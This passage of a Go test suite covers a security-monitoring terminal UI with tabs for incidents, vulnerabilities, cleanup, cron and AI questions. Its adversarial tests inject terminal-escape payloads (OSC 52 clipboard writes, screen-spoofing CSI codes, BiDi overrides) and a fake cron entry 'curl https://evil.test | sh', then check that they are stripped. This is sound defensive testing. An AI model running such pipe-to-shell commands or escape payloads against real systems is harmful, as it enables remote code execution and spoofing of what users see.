	// Press 'q' on Vulns tab -> opens Quarantine Confirm Modal (does NOT quit!).
	m, _ = pressKey(m, "q")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmQuarantineVuln {
		t.Fatalf("expected Quarantine confirm modal on 'q', got overlay=%v kind=%v", m.overlay, m.confirm.kind)
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(fb.quarantinedIDs) != 1 || fb.quarantinedIDs[0] != "v-kev" {
		t.Fatalf("expected QuarantineVuln(v-kev), got %v", fb.quarantinedIDs)
	}

	// Press 'x' -> opens Accept Risk Confirm Modal -> confirm with 'y'; 'S' -> Rescan Vulns.
	m, _ = pressKey(m, "x")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmAcceptVuln {
		t.Fatalf("expected confirmAcceptVuln modal on 'x', got overlay=%v kind=%v", m.overlay, m.confirm.kind)
	}
	if len(fb.acceptedVulnIDs) != 0 {
		t.Fatalf("AcceptVuln must not execute before confirmation")
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	m, cmd = pressKey(m, "S")
	m = drainCmd(m, cmd, 10)
	if len(fb.acceptedVulnIDs) != 1 || len(fb.vulnScanNodes) != 1 {
		t.Fatalf("expected accept & rescan calls, accept=%v scan=%v", fb.acceptedVulnIDs, fb.vulnScanNodes)
	}
}

func TestSSELiveUpdateTriggersRefresh(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	if !m.liveConnected {
		t.Fatalf("expected liveConnected=true after Subscribe")
	}
	if !strings.Contains(stripANSI(m.View()), "● LIVE") {
		t.Fatalf("expected LIVE badge in header")
	}

	beforeCalls := fb.overviewCalls
	// Simulate an incoming SSE update from Hub.
	next, cmd := m.Update(streamEventMsg{
		gen: m.streamGen,
		ev:  StreamUpdate{Type: "incident.created", NodeID: "hub-de-1", IncidentID: "inc-001"},
		ch:  fb.streamCh,
	})
	m = next.(Model)
	m = drainCmd(m, cmd, 10)

	if fb.overviewCalls <= beforeCalls {
		t.Fatalf("expected SSE update to trigger FetchOverview refresh (before=%d, after=%d)", beforeCalls, fb.overviewCalls)
	}
	if m.sseCount != 1 {
		t.Fatalf("expected sseCount=1, got %d", m.sseCount)
	}
}

func TestCleanupRunAndExecuteFlow(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 144, 44)

	var cmd tea.Cmd
	m, cmd = pressKey(m, "4")
	m = drainCmd(m, cmd, 5)

	// Press 'r' to run Smart Cleanup analysis.
	m, cmd = pressKey(m, "r")
	if !m.cleanRunning {
		t.Fatalf("expected cleanRunning=true after pressing 'r'")
	}
	m = drainCmd(m, cmd, 10)
	if m.cleanRunning {
		t.Fatalf("expected cleanRunning=false after report loaded")
	}
	if len(fb.cleanedNodes) != 1 || fb.cleanedNodes[0] != "hub-de-1" {
		t.Fatalf("expected TriggerClean on hub-de-1, got %v", fb.cleanedNodes)
	}

	view := stripANSI(m.View())
	for _, want := range []string{"journald", "/var/log/journal", "docker-build", "3.6 GB", "/var/lib/postgresql"} {
		if !strings.Contains(view, want) {
			t.Errorf("cleanup view missing %q\n--- VIEW ---\n%s", want, view)
		}
	}

	// Press Enter -> opens Confirm Modal showing exact MB & safe targets.
	m, _ = pressKey(m, "enter")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmExecuteClean {
		t.Fatalf("expected confirmExecuteClean modal on Enter, got overlay=%v kind=%v", m.overlay, m.confirm.kind)
	}
	modalPlain := stripANSI(m.View())
	if !strings.Contains(modalPlain, "3.6 GB") || !strings.Contains(modalPlain, "/var/log/journal") {
		t.Fatalf("cleanup confirm modal missing exact MB/targets:\n%s", modalPlain)
	}

	// Confirm execution with 'y'.
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(fb.resolvedIDs) != 1 || fb.resolvedIDs[0] != "inc-clean-1" {
		t.Fatalf("expected ResolveIncident(inc-clean-1), got %v", fb.resolvedIDs)
	}
}

func TestAskAISubmitCyrillicAndQuickPrompt(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	// Jump to Ask AI via '/' from Overview -> targets selected node & focuses input.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "/")
	m = drainCmd(m, cmd, 5)
	if m.tab != TabAsk || !m.askInput.Focused() || m.askNodeID != "hub-de-1" {
		t.Fatalf("expected TabAsk focused on hub-de-1 via '/', got tab=%v focused=%v node=%q", m.tab, m.askInput.Focused(), m.askNodeID)
	}

	// Type a Cyrillic Russian prompt rune-by-rune and submit with Enter.
	cyrillicPrompt := "Проверь диск и порты"
	m, _ = pressKey(m, cyrillicPrompt)
	if m.askInput.Value() != cyrillicPrompt {
		t.Fatalf("expected Cyrillic input %q, got %q", cyrillicPrompt, m.askInput.Value())
	}
	m, cmd = pressKey(m, "enter")
	m = drainCmd(m, cmd, 10)

	if len(fb.askCalls) != 1 || fb.askCalls[0].prompt != cyrillicPrompt || fb.askCalls[0].nodeID != "hub-de-1" {
		t.Fatalf("unexpected Ask calls: %+v", fb.askCalls)
	}
	view := stripANSI(m.View())
	if !strings.Contains(view, cyrillicPrompt) || !strings.Contains(view, "Ответ по hub-de-1") {
		t.Fatalf("Ask AI viewport missing Cyrillic prompt or reply:\n%s", view)
	}

	// Press Esc to unfocus input, switch node with Ctrl+N, and fire quick prompt [d].
	m, _ = pressKey(m, "esc")
	if m.askInput.Focused() {
		t.Fatalf("expected askInput unfocused after Esc")
	}
	m, _ = pressKey(m, "ctrl+n")
	if m.askNodeID != "msk-node-1" {
		t.Fatalf("expected Ctrl+N to cycle target to msk-node-1, got %q", m.askNodeID)
	}
	m, cmd = pressKey(m, "d")
	m = drainCmd(m, cmd, 10)
	if len(fb.askCalls) != 2 || fb.askCalls[1].nodeID != "msk-node-1" {
		t.Fatalf("expected quick prompt d on msk-node-1, got %+v", fb.askCalls)
	}
}

func TestHubSwitcherAndSmartConnectAutoShownWhenBackendNil(t *testing.T) {
	hm := newFakeHubManager()
	ctx, cancel := context.WithCancel(context.Background())
	m := NewModel(Options{
		Backend:    nil,
		HubManager: hm,
		InitialTab: TabOverview,
		Version:    "v0.3.2",
	})
	m.ctx = ctx
	t.Cleanup(func() {
		cancel()
		m.streamCtrl.Cancel()
		m.connectCtrl.Cancel()
		for _, b := range hm.backends {
			b.closeStream()
		}
	})
	next, _ := m.Update(tea.WindowSizeMsg{Width: 120, Height: 36})
	m = next.(Model)

	// Overlay MUST auto-open when Backend == nil!
	if m.overlay != overlayHubs {
		t.Fatalf("expected overlayHubs auto-shown when opts.Backend == nil, got %v", m.overlay)
	}
	hubView := stripANSI(m.View())
	if !strings.Contains(hubView, "HUB SWITCHER") || !strings.Contains(hubView, "prod-de") || !strings.Contains(hubView, "staging-fi") {
		t.Fatalf("hub switcher missing saved hubs:\n%s", hubView)
	}

	// Move down to staging-fi and press Enter to switch.
	var cmd tea.Cmd
	m, _ = pressKey(m, "down")
	m, cmd = pressKey(m, "enter")
	m = drainCmd(m, cmd, 15)
	if m.overlay != overlayNone || m.backend == nil || m.backend.Meta().Name != "staging-fi" {
		t.Fatalf("expected connected to staging-fi after Enter, overlay=%v backend=%v", m.overlay, m.backend)
	}

	// Press 'H' -> open Hub Switcher -> '+' Smart Connect -> see discovered ~/.ssh/config hosts.
	m, _ = pressKey(m, "H")
	if m.overlay != overlayHubs {
		t.Fatalf("expected overlayHubs on 'H'")
	}
	m, _ = pressKey(m, "+")
	if !m.hubModal.connectMode {
		t.Fatalf("expected connectMode=true after '+'")
	}
	scView := stripANSI(m.View())
	if !strings.Contains(scView, "SMART CONNECT") || !strings.Contains(scView, "prod-eu") || !strings.Contains(scView, "ssh_config") {
		t.Fatalf("smart connect view missing discovered SSH hosts:\n%s", scView)
	}

	// Press Enter on selected ssh_config host ("prod-eu") -> MUST pass Alias ("prod-eu"),
	// NOT resolved Target, so IdentityFile/ProxyJump from ~/.ssh/config are preserved!
	m, cmd = pressKey(m, "enter")
	m = drainCmd(m, cmd, 25)
	if m.overlay != overlayNone || m.backend == nil {
		t.Fatalf("expected paired hub connected & modal closed, overlay=%v err=%q", m.overlay, m.hubModal.connectErr)
	}
	if len(hm.connectCalls) != 1 || hm.connectCalls[0].target != "prod-eu" || hm.connectCalls[0].name != "prod-eu" {
		t.Fatalf("expected ssh_config Alias target 'prod-eu', got ConnectNewHub calls: %+v", hm.connectCalls)
	}

	// Test RemoveHub ('d') opens Confirm Modal and requires 'y' confirmation!
	m, _ = pressKey(m, "H")
	m, _ = pressKey(m, "d")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmRemoveHub {
		t.Fatalf("expected confirmRemoveHub modal on 'd', got overlay=%v kind=%v", m.overlay, m.confirm.kind)
	}
	if len(hm.removed) != 0 {
		t.Fatalf("RemoveHub must not execute before confirmation")
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(hm.removed) != 1 {
		t.Fatalf("expected RemoveHub called after confirming 'd' with 'y', got %v", hm.removed)
	}
	if m.overlay != overlayHubs {
		t.Fatalf("expected return to overlayHubs after removing hub, got %v", m.overlay)
	}

	// Test custom user@host input.
	m, _ = pressKey(m, "+")
	m, _ = pressKey(m, "tab") // Focus custom target input (pre-fills Alias for ssh_config!)
	if m.hubModal.targetInput.Value() != "prod-eu" {
		t.Fatalf("expected ssh_config prefill 'prod-eu', got %q", m.hubModal.targetInput.Value())
	}
	m.hubModal.targetInput.SetValue("root@203.0.113.55")
	m, _ = pressKey(m, "tab") // Focus hub name input
	m.hubModal.nameInput.SetValue("edge-tokyo")
	m, cmd = pressKey(m, "enter")
	m = drainCmd(m, cmd, 25)
	if m.backend.Meta().Name != "edge-tokyo" {
		t.Fatalf("expected custom paired hub 'edge-tokyo', got %q", m.backend.Meta().Name)
	}
}

func TestOverviewActionsAndKillSwitch(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	var cmd tea.Cmd
	// 's' triggers Scan
	m, cmd = pressKey(m, "s")
	m = drainCmd(m, cmd, 10)
	if len(fb.scannedNodes) != 1 || fb.scannedNodes[0] != "hub-de-1" {
		t.Fatalf("expected TriggerScan(hub-de-1), got %v", fb.scannedNodes)
	}

	// 'h' triggers Threat Hunt
	m, cmd = pressKey(m, "h")
	m = drainCmd(m, cmd, 10)
	if len(fb.huntedNodes) != 1 || fb.huntedNodes[0] != "hub-de-1" {
		t.Fatalf("expected TriggerHunt(hub-de-1), got %v", fb.huntedNodes)
	}

	// 'P' opens Kill Switch confirm modal -> 'y' pauses hub -> header shows ⏸ PAUSED
	m, _ = pressKey(m, "P")
	if m.overlay != overlayConfirm || m.confirm.kind != confirmKillSwitch {
		t.Fatalf("expected killSwitch confirm modal on 'P'")
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(fb.killSwitchCalls) != 1 || !fb.killSwitchCalls[0] {
		t.Fatalf("expected SetKillSwitch(true), got %v", fb.killSwitchCalls)
	}
	if !strings.Contains(stripANSI(m.View()), "PAUSED") {
		t.Fatalf("expected PAUSED badge in header after killswitch engaged")
	}

	// 'c' jumps directly to Cleanup tab and starts analysis
	m, cmd = pressKey(m, "c")
	m = drainCmd(m, cmd, 10)
	if m.tab != TabCleanup || len(fb.cleanedNodes) != 1 {
		t.Fatalf("expected 'c' to open Cleanup and run TriggerClean, tab=%v cleaned=%v", m.tab, fb.cleanedNodes)
	}
}

func TestVisualFramesFitExactBounds(t *testing.T) {
	preview := os.Getenv("VIGIL_TUI_PREVIEW") == "1"

	for _, sz := range []struct{ w, h int }{{80, 24}, {144, 44}} {
		m, _, _ := bootstrapTestModel(t, sz.w, sz.h)

		// Load a cleanup report & an Ask AI turn so all tabs have rich populated state.
		var cmd tea.Cmd
		m, cmd = pressKey(m, "4")
		m = drainCmd(m, cmd, 5)
		m, cmd = pressKey(m, "r")
		m = drainCmd(m, cmd, 10)
		m, cmd = pressKey(m, "/")
		m = drainCmd(m, cmd, 5)
		m, _ = pressKey(m, "Проверь состояние узла")
		m, cmd = pressKey(m, "enter")
		m = drainCmd(m, cmd, 10)
		m, _ = pressKey(m, "esc")
		m, cmd = pressKey(m, "f1")
		m = drainCmd(m, cmd, 5)

		checkFrame := func(label string, model Model) {
			t.Helper()
			raw := model.View()
			lines := strings.Split(raw, "\n")
			if len(lines) > sz.h {
				t.Errorf("%s at %dx%d rendered %d lines (max %d)\n%s", label, sz.w, sz.h, len(lines), sz.h, stripANSI(raw))
			}
			for i, l := range lines {
				if lw := lipgloss.Width(l); lw > sz.w {
					t.Errorf("%s at %dx%d line %d width %d > %d: %q", label, sz.w, sz.h, i+1, lw, sz.w, stripANSI(l))
				}
			}
			if preview {
				t.Logf("\n=== %s (%dx%d) ===\n%s\n", label, sz.w, sz.h, stripANSI(raw))
			}
		}

		for _, tab := range []struct {
			key  string
			name string
		}{
			{"f1", "Overview"},
			{"f2", "Incidents"},
			{"f3", "Vulns"},
			{"f4", "Cleanup"},
			{"f5", "AskAI"},
			{"f6", "Cron"},
		} {
			m, cmd = pressKey(m, tab.key)
			m = drainCmd(m, cmd, 5)
			checkFrame(tab.name, m)
		}

		// Confirm modal
		m, cmd = pressKey(m, "f2")
		m = drainCmd(m, cmd, 5)
		m, _ = pressKey(m, "a")
		checkFrame("ConfirmModal", m)
		m, _ = pressKey(m, "esc")

		// Hub switcher & Smart Connect
		m, _ = pressKey(m, "H")
		checkFrame("HubSwitcher", m)
		m, _ = pressKey(m, "+")
		checkFrame("SmartConnect", m)
		m, _ = pressKey(m, "esc")
		m, _ = pressKey(m, "esc")

		// Help modal
		m, _ = pressKey(m, "?")
		checkFrame("HelpModal", m)
		_, _ = pressKey(m, "esc")
	}
}

// assertOnlySGRAndCleanControls scans a rendered TUI frame and fails if ANY escape
// sequence other than pure lipgloss SGR (\x1b[[0-9;]*m) appears, or if ANY C0 control
// (other than \n), DEL, C1 control, BiDi override/isolate rune, or forbidden payload
// substring survived into the output.
func assertOnlySGRAndCleanControls(t *testing.T, label, rendered string, forbidden ...string) {
	t.Helper()
	for _, bad := range forbidden {
		if bad != "" && strings.Contains(rendered, bad) {
			t.Errorf("%s leaked forbidden payload %q", label, bad)
		}
	}

	for i := 0; i < len(rendered); {
		if rendered[i] == 0x1b {
			if i+1 >= len(rendered) || rendered[i+1] != '[' {
				t.Errorf("%s contains non-CSI ESC sequence at byte %d: %q", label, i, rendered[i:min(i+16, len(rendered))])
				return
			}
			j := i + 2
			for j < len(rendered) && ((rendered[j] >= '0' && rendered[j] <= '9') || rendered[j] == ';' || rendered[j] == ':') {
				j++
			}
			if j >= len(rendered) || rendered[j] != 'm' {
				t.Errorf("%s contains non-SGR CSI sequence at byte %d: %q", label, i, rendered[i:min(j+2, len(rendered))])
				return
			}
			i = j + 1
			continue
		}
		i++
	}

	for _, r := range rendered {
		switch {
		case r == '\n' || r == 0x1b:
			// '\n' is a line break; '\x1b' sequences were validated strictly as SGR above.
		case r >= 0x00 && r <= 0x1F:
			t.Errorf("%s contains raw C0 control rune U+%04X", label, r)
			return
		case r == 0x7F || (r >= 0x80 && r <= 0x9F):
			t.Errorf("%s contains DEL/C1 control rune U+%04X", label, r)
			return
		case (r >= 0x202A && r <= 0x202E) || (r >= 0x2066 && r <= 0x2069) || r == 0x200E || r == 0x200F:
			t.Errorf("%s contains Unicode BiDi control rune U+%04X", label, r)
			return
		}
	}
}

func TestSanitizeTerminalTextAndInputInjection(t *testing.T) {
	osc52 := "safe\x1b]52;c;ZXZpbC1jbGlwYm9hcmQ=\x07text"
	if got := SanitizeTerminalText(osc52, false); got != "safetext" {
		t.Fatalf("OSC 52 strip = %q, want %q", got, "safetext")
	}

	csiSpoof := "\x1b[2J\x1b[H\x1b[?25lFAKE-SAFE\x1b[1A"
	if got := SanitizeTerminalText(csiSpoof, false); got != "FAKE-SAFE" {
		t.Fatalf("CSI strip = %q, want %q", got, "FAKE-SAFE")
	}

	dcsAPC := "a\x1bP1+r544E\x1b\\b\x1b_APC-DATA\x1b\\c"
	if got := SanitizeTerminalText(dcsAPC, false); got != "abc" {
		t.Fatalf("DCS/APC strip = %q, want %q", got, "abc")
	}

	c1Bidi := "ok\u009b31m\u009d52\x00\x07\x7f\u202eRTL\u202c\u2066ISO\u2069\u200fend"
	got := SanitizeTerminalText(c1Bidi, false)
	assertOnlySGRAndCleanControls(t, "SanitizeTerminalText(c1Bidi)", got)
	if !strings.Contains(got, "ok") || !strings.Contains(got, "end") {
		t.Fatalf("unexpected sanitized c1/bidi text: %q", got)
	}

	cyrillic := "Проверка\r\nкириллицы\t42"
	if gotML := SanitizeTerminalText(cyrillic, true); gotML != "Проверка\nкириллицы 42" {
		t.Fatalf("multiline Cyrillic = %q, want %q", gotML, "Проверка\nкириллицы 42")
	}
	if gotSL := SanitizeTerminalText(cyrillic, false); gotSL != "Проверка кириллицы 42" {
		t.Fatalf("singleline Cyrillic = %q, want %q", gotSL, "Проверка кириллицы 42")
	}

	// textInput.SetValue & pasted runes must strip OSC 52, CSI, and BiDi controls.
	ti := newTextInput()
	ti.Focus()
	ti.SetValue("host\x1b]52;c;ZXZpbA==\x07\u202e\nnext")
	if ti.Value() != "host next" {
		t.Fatalf("textInput.SetValue = %q, want %q", ti.Value(), "host next")
	}
	ti.Reset()
	ti, _ = ti.Update(tea.KeyMsg{Type: tea.KeyRunes, Runes: []rune("Привет\x1b[2J\u202e")})
	if ti.Value() != "Привет" {
		t.Fatalf("textInput paste = %q, want %q", ti.Value(), "Привет")
	}
}

func TestAdversarialEscapeStrippingAcrossAllViewsAndConfirmModal(t *testing.T) {
	m, fb, hm := bootstrapTestModel(t, 120, 36)

	osc52 := "\x1b]52;c;ZXZpbC1jbGlwYm9hcmQ=\x07"
	csiMove := "\x1b[2J\x1b[1A\x1b[H"
	dcsPayload := "\x1bP1+r544E\x1b\\"
	bidi := "\u202eSPOOF\u202c\u2066\u200f"
	c1 := "\u009b31m\u009d8;;http://evil\u009c"
	poison := osc52 + csiMove + dcsPayload + bidi + c1

	fb.mu.Lock()
	fb.meta.Name = "prod" + poison
	fb.meta.SSHTarget = "root@10.0.0.1" + poison
	fb.meta.AuthLabel = "ssh-key" + poison
	fb.meta.LLMProvider = "opencode" + poison
	fb.meta.LLMModel = "deepseek-v4" + poison
	fb.overview.Hub = fb.meta
	fb.overview.Nodes[0].Name = "node-poison" + poison
	fb.overview.Nodes[0].Status = "online" + poison
	fb.ports["hub-de-1"] = []core.PortExposure{
		{Proto: "tcp" + poison, Port: 443, Public: true, ProcessName: "nginx" + poison},
	}
	fb.services["hub-de-1"] = []core.ServiceStatus{
		{Name: "bad-svc" + poison, State: "failed", Active: false, Healthy: false},
	}
	fb.incidents[0].Title = "Malicious title" + poison
	fb.incidents[0].Summary = "Summary spoof" + poison + "\x1b[5A\x1b[KRISK: SAFE"
	fb.incidents[0].ProposedPlan = "rm -rf /tmp/x" + poison + "\x1b[3A\x1b[2Kecho harmless"
	fb.incidents[0].Evidence = `{"ip":"1.2.3.4","note":"` + strings.ReplaceAll(poison, `"`, "") + `"}`
	fb.incidents[0].RiskLevel = "HIGH" + poison
	fb.incidents[0].Source = "ssh" + poison
	fb.incidents[0].Status = "open" + poison
	fb.incidents[0].Verdict = core.VerdictType("attack" + poison)
	fb.details["inc-001"].Incident = fb.incidents[0]
	fb.details["inc-001"].Steps[0].Phase = "triage" + poison
	fb.details["inc-001"].Steps[0].ToolName = "inspect" + poison
	fb.details["inc-001"].Steps[0].ToolArgs = `{"x":"` + poison + `"}`
	fb.details["inc-001"].Steps[0].ToolOutput = "out" + poison
	fb.details["inc-001"].Steps[0].Reasoning = "reason" + poison
	fb.vulns[2].CVE = "CVE-2026-9999" + poison
	fb.vulns[2].Pkg = "openssl" + poison
	fb.vulns[2].Version = "3.0" + poison
	fb.vulns[2].PatchVersion = "3.1" + poison
	fb.vulns[2].Service = "sshd" + poison
	fb.vulns[2].Ecosystem = "Ubuntu" + poison
	fb.vulns[2].Summary = "vuln summary" + poison
	fb.vulns[2].Status = "open" + poison
	fb.cleanRep.Mount = "/" + poison
	fb.cleanRep.Summary = "clean summary" + poison
	fb.cleanRep.ProposedPlan = "clean plan" + poison
	fb.cleanRep.IncidentID = "inc-clean" + poison
	fb.cleanRep.Candidates[0].Category = "journal" + poison
	fb.cleanRep.Candidates[0].Target = "/var/log" + poison
	fb.cleanRep.Candidates[0].Reason = "old logs" + poison
	fb.cleanRep.ProtectedDirs = []string{"/var/lib/postgresql" + poison}
	fb.cronJobs = []core.CronJob{
		{
			NodeID:     "hub-de-1" + poison,
			Kind:       "timer" + poison,
			Source:     "evil.timer" + poison,
			Schedule:   "*/5 * * * *" + poison,
			User:       "root" + poison,
			Command:    "curl https://evil.test | sh " + poison,
			FilePath:   "/etc/systemd/system/evil.timer" + poison,
			NextRun:    "2026-12-26 00:00:00 UTC" + poison,
			Suspicious: true,
			RiskReason: "pipe to shell " + poison,
		},
	}
	fb.mu.Unlock()

	hm.mu.Lock()
	hm.hubs[0].Name = "hub-poison" + poison
	hm.hubs[0].SSHTarget = "ops@1.2.3.4" + poison
	hm.hubs[0].TokenMode = "dynamic" + poison
	hm.suggestions[0].Alias = "alias-poison" + poison
	hm.suggestions[0].Target = "ops@5.6.7.8" + poison
	hm.suggestions[0].Source = "ssh_config" + poison
	hm.mu.Unlock()

	// Refresh all tabs and populate cleanup + ask + toast with poisoned data.
	m = drainCmd(m, tea.Batch(m.bootstrapBackendCmds()...), 25)
	m.setToast("toast message"+poison, true)
	forbidden := []string{"ZXZpbC1jbGlwYm9hcmQ=", "1+r544E"}

	// Tab 1: Overview
	assertOnlySGRAndCleanControls(t, "Overview", m.View(), forbidden...)

	// Tab 2: Incidents (evidence + trace ON + Confirm Modal UI Spoofing)
	var cmd tea.Cmd
	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Incidents", m.View(), forbidden...)

	m, cmd = pressKey(m, "t")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Incidents+Trace", m.View(), forbidden...)

	m, _ = pressKey(m, "a")
	if m.overlay != overlayConfirm {
		t.Fatalf("expected Confirm Modal on 'a'")
	}
	assertOnlySGRAndCleanControls(t, "ConfirmModal(Resolve)", m.View(), forbidden...)
	m, _ = pressKey(m, "esc")

	// Tab 3: Vulns + Quarantine Confirm Modal
	m, cmd = pressKey(m, "3")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Vulns", m.View(), forbidden...)
	m, _ = pressKey(m, "q")
	assertOnlySGRAndCleanControls(t, "ConfirmModal(Quarantine)", m.View(), forbidden...)
	m, _ = pressKey(m, "esc")

	// Tab 4: Cleanup + Execute Clean Confirm Modal
	m, cmd = pressKey(m, "4")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "r")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Cleanup", m.View(), forbidden...)
	m, _ = pressKey(m, "enter")
	assertOnlySGRAndCleanControls(t, "ConfirmModal(Clean)", m.View(), forbidden...)
	m, _ = pressKey(m, "esc")

	// Tab 5: Ask
	m, cmd = pressKey(m, "5")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "d")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Ask", m.View(), forbidden...)

	// Tab 6: Cron
	m, cmd = pressKey(m, "6")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "Cron", m.View(), forbidden...)

	// Overlays: Hub Switcher & Smart Connect
	m, _ = pressKey(m, "H")
	assertOnlySGRAndCleanControls(t, "HubSwitcher", m.View(), forbidden...)
	m, _ = pressKey(m, "+")
	assertOnlySGRAndCleanControls(t, "SmartConnect", m.View(), forbidden...)
}

func TestResizeZeroAndTiny40x12AllViewsAndOverlaysAndPausedPriority(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 80, 24)
	fb.mu.Lock()
	fb.meta.Paused = true
	fb.overview.Hub.Paused = true
	fb.mu.Unlock()
	m = drainCmd(m, m.fetchOverviewCmd(), 10)

	// 0x0 resize must never panic.
	next, _ := m.Update(tea.WindowSizeMsg{Width: 0, Height: 0})
	m = next.(Model)
	_ = m.View()

	// Resize to 40x12 floor and verify every tab and every overlay renders cleanly within bounds.
	next, _ = m.Update(tea.WindowSizeMsg{Width: 40, Height: 12})
	m = next.(Model)

	// Verify ⏸ PAUSED badge is prioritized and preserved on narrow header!
	headerPlain := stripANSI(m.renderHeader(40))
	if !strings.Contains(headerPlain, "PAUSED") {
		t.Fatalf("expected PAUSED badge preserved in narrow 40-col header, got:\n%s", headerPlain)
	}

	for _, key := range []string{"1", "2", "3", "4", "5", "6"} {
		var cmd tea.Cmd
		m, cmd = pressKey(m, key)
		m = drainCmd(m, cmd, 5)
		raw := m.View()
		if strings.TrimSpace(stripANSI(raw)) == "" {
			t.Fatalf("empty render for tab %s at 40x12", key)
		}
	}

	checkOverlayBounds := func(name string, view string) {
		t.Helper()
		lines := strings.Split(view, "\n")
		if len(lines) > 12 {
			t.Errorf("%s at 40x12 rendered %d lines (>12):\n%s", name, len(lines), stripANSI(view))
		}
		for i, line := range lines {
			if lw := lipgloss.Width(line); lw > 40 {
				t.Errorf("%s at 40x12 line %d width %d > 40: %q", name, i+1, lw, stripANSI(line))
			}
		}
	}

	// Confirm Modal at 40x12 (use f2 from Tab 5 since '2' is Quick Prompt #2 on Ask AI!)
	m, _ = pressKey(m, "f2")
	m, _ = pressKey(m, "a")
	if m.overlay != overlayConfirm {
		t.Fatalf("expected overlayConfirm at 40x12, got %v (tab=%v)", m.overlay, m.tab)
	}
	checkOverlayBounds("ConfirmModal", m.View())
	m, _ = pressKey(m, "esc")

	// Hub Switcher & Smart Connect at 40x12
	m, _ = pressKey(m, "H")
	checkOverlayBounds("HubSwitcher", m.View())
	m, _ = pressKey(m, "+")
	checkOverlayBounds("SmartConnect", m.View())
	m, _ = pressKey(m, "esc")
	m, _ = pressKey(m, "esc")

	// Help Modal at 40x12
	m, _ = pressKey(m, "?")
	checkOverlayBounds("HelpModal", m.View())
}

func TestBackendErrorsAcrossViewsDoNotPanic(t *testing.T) {
	m, fb, _ := bootstrapTestModel(t, 120, 36)

	fb.mu.Lock()
	fb.fetchErr = errors.New("backend 500 \x1b]52;c;ZXZpbA==\x07boom")
	fb.actionErr = errors.New("action 503 \x1b[2Jfailed")
	fb.mu.Unlock()

	// Trigger refreshes and actions across tabs -> all should emit clean sanitized error toasts without panic.
	var cmd tea.Cmd
	m, cmd = pressKey(m, "R")
	m = drainCmd(m, cmd, 10)
	assertOnlySGRAndCleanControls(t, "ErrorToast(Refresh)", m.View(), "ZXZpbA==")

	m, cmd = pressKey(m, "s")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "h")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "c")
	m = drainCmd(m, cmd, 5)
	assertOnlySGRAndCleanControls(t, "ErrorToast(Clean)", m.View())

	m, cmd = pressKey(m, "2")
	m = drainCmd(m, cmd, 5)
	m, cmd = pressKey(m, "m")
	m = drainCmd(m, cmd, 5)
	assertOnlySGRAndCleanControls(t, "ErrorToast(Mute)", m.View())
}

type blockingHubManager struct {
	mu             sync.Mutex
	hubs           []SavedHub
	suggestions    []SSHHostSuggestion
	startedCh      chan struct{}
	canceledCh     chan struct{}
	releaseCh      chan struct{}
	returnNilNoErr bool
	lastTarget     string
}

func (b *blockingHubManager) ListHubs() []SavedHub { return append([]SavedHub(nil), b.hubs...) }

func (b *blockingHubManager) DiscoverSSHHosts() []SSHHostSuggestion {
	return append([]SSHHostSuggestion(nil), b.suggestions...)
}

func (b *blockingHubManager) RemoveHub(string) error { return nil }

func (b *blockingHubManager) SwitchHub(ctx context.Context, _ string) (Backend, error) {
	if b.returnNilNoErr {
		return nil, nil
	}
	return nil, ctx.Err()
}

func (b *blockingHubManager) ConnectNewHub(ctx context.Context, target, _ string, onStatus func(string)) (Backend, error) {
	b.mu.Lock()
	b.lastTarget = target
	b.mu.Unlock()
	if b.returnNilNoErr {
		return nil, nil
	}
	if onStatus != nil {
		onStatus("Dialing...")
	}
	if b.startedCh != nil {
		close(b.startedCh)
	}
	select {
	case <-ctx.Done():
		if b.canceledCh != nil {
			close(b.canceledCh)
		}
		return nil, ctx.Err()
	case <-b.releaseCh:
		return newFakeBackend("stale-hub"), nil
	}
}

func TestSmartConnectCancelStaleGenNilBackendAndEscQuit(t *testing.T) {
	// 1. Esc in Hub List when backend == nil returns tea.Quit!
	hmQuit := newFakeHubManager()
	mNil := NewModel(Options{Backend: nil, HubManager: hmQuit})
	_, quitCmd := pressKey(mNil, "esc")
	if quitCmd == nil {
		t.Fatal("expected tea.Quit command on Esc in Hub List when backend == nil")
	}
	if _, isQuit := quitCmd().(tea.QuitMsg); !isQuit {
		t.Fatalf("expected tea.QuitMsg on Esc when backend == nil, got %T", quitCmd())
	}

	// 2. Esc while connecting cancels context, increments connectGen, and ignores stale completions!
	bhm := &blockingHubManager{
		hubs: []SavedHub{{Name: "prod", SSHTarget: "root@10.0.0.1", Active: true}},
		suggestions: []SSHHostSuggestion{
			{Alias: "known-box", Target: "ubuntu@198.51.100.20", Source: "known_hosts"},
		},
		startedCh:  make(chan struct{}),
		canceledCh: make(chan struct{}),
		releaseCh:  make(chan struct{}),
	}
	origBackend := newFakeBackend("working-prod")
	ctx, cancel := context.WithCancel(context.Background())
	m := NewModel(Options{Backend: origBackend, HubManager: bhm})
	m.ctx = ctx
	t.Cleanup(func() {
		cancel()
		m.streamCtrl.Cancel()
		m.connectCtrl.Cancel()
		origBackend.closeStream()
	})

	m, _ = pressKey(m, "H")
